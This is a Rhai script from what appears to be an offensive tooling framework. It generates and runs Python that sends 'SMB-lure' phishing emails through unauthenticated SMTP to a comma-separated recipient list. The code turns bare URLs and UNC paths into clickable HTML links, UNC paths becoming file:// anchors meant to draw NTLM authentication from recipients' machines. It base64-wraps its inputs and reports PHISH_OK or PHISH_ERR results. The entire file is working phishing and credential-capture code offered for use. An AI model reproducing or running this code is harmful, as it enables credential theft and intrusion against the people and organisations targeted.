// phish_send.rhai - send the SMB-lure phishing email via unauthenticated SMTP.
// multipart/alternative; linkifies bare http(s) URLs and UNC paths into clean
// HTML anchors (bracket lures like [http://host/] linkify to the bare URL).
// args: panel smtp_host mail_from rcpt_csv subject body_b64

let venv = "./data/ad_bridge";
let smtp = args[1];
let mfrom = args[2];
let rcpts = args[3];
let subject = args[4];
let body64 = args[5];
if smtp == "" || mfrom == "" || rcpts == "" || body64 == "" {
    return "ERROR usage: phish_send panel smtp_host mail_from rcpt_csv subject body_b64";
}
let b64_smtp = internal_base64_encode(smtp);
let b64_mfrom = internal_base64_encode(mfrom);
let b64_rcpts = internal_base64_encode(rcpts);
let b64_subject = internal_base64_encode(subject);
let b64_body64 = internal_base64_encode(body64);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import smtplib, re as _re\nfrom email.mime.text import MIMEText\nfrom email.mime.multipart import MIMEMultipart\nsmtp = _b64d(\"" + b64_smtp + "\")\nmfrom = _b64d(\"" + b64_mfrom + "\")\nrcpts = _b64d(\"" + b64_rcpts + "\")\nsubject = _b64d(\"" + b64_subject + "\")\nbody64 = _b64d(\"" + b64_body64 + "\")\nbody = _b64.b64decode(body64).decode(errors=\"replace\")\nmsg = MIMEMultipart(\"alternative\")\nmsg.attach(MIMEText(body, \"plain\", \"utf-8\"))\n_html = body.replace(\"&\", \"&amp;\").replace(\"<\", \"&lt;\")\n_html = _re.sub(r\"\\[?(https?://[^\\]\\s<]+)\\]?\", '<a href=\"\\1\">\\1</a>', _html)\n_html = _re.sub(r\"(\\\\\\\\[0-9][^\\s<]*)\", '<a href=\"file://///\\1\">link</a>', _html)\n_html = _html.replace(\"\\n\", \"<br>\")\nmsg.attach(MIMEText(_html, \"html\", \"utf-8\"))\nmsg[\"Subject\"] = subject\nmsg[\"From\"] = mfrom\nmsg[\"To\"] = rcpts.replace(\",\", \", \")\ntry:\n    s = smtplib.SMTP(smtp, 25, timeout=20)\n    s.ehlo()\n    refused = s.sendmail(mfrom, [r.strip() for r in rcpts.split(\",\") if r.strip()], msg.as_string())\n    s.quit()\n    if refused:\n        print(\"PHISH_PARTIAL refused=\" + str(refused))\n    else:\n        print(\"PHISH_OK sent_to=\" + rcpts)\nexcept Exception as e:\n    print(\"PHISH_ERR \" + str(e)[:250])\n";
return internal_python_in_venv(venv, code);
